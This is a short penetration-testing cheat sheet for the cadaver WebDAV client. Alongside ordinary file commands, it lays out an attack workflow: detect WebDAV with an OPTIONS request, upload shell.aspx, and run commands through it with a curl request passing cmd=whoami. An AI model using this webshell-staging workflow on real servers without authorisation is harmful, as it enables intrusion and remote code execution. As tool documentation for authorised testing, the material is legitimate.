# Introduction

+ cadaver is a command-line WebDAV client — navigate, list, upload, download, copy, move, and lock resources over HTTP(S) with WebDAV extensions.
+ cadaver is the DAV equivalent of an FTP shell — handy when you find an exposed WebDAV share (PUT + executable extension often leads to a webshell).
+ Interactive prompt (`dav:/>`) with familiar commands (ls, put, get, mkcol, delete) and a `!` shell-exec escape.
+ Talks to IIS, Apache mod_dav, Nginx dav modules, and most commercial WebDAV endpoints.

# Commands

1. **Connect to a WebDAV server:**
```bash
$ cadaver http://SERVER/webdav/
```
+ Prompts for credentials if the share requires auth.

2. **Common interactive workflow once connected:**
```bash
dav:/> ls
dav:/> put /opt/shell.aspx
dav:/> get report.docx
```
+ `put` uploads (grab shell.aspx to /webdav/ if IIS allows .aspx Write), `get` downloads.

3. **Create a directory / manipulate structure:**
```bash
dav:/> mkcol backups
dav:/> copy shell.aspx backups/
dav:/> delete unwanted.txt
```

4. **Escape to the local OS shell for quick webshell testing:**
```bash
dav:/> !curl http://SERVER/webdav/shell.aspx?cmd=whoami
```

## Options

+ `-u user` / `-p pass` — supply credentials non-interactively.
+ `--use-proxy` — honor HTTP_PROXY env var; useful when egress is restricted.
+ `~/.cadaverrc` — persistent per-host settings; `lock`/`unlock`/`propget`/`propset` handle extended DAV ops.

## Notes

+ Kali: `apt install cadaver`; Arch: `pacman -S cadaver` (or `yay -S cadaver` if in AUR only).
+ Classic pentest flow: discover DAV via an OPTIONS check (`curl -X OPTIONS -i http://server/ | grep -i dav`) — then stage a webshell and execute it.
+ Watch the allowed verbs: PROPFIND lists, PUT/POST write; if PUT is disabled, MKCOL/PROPPATCH tricks or existing shells are better alternatives.
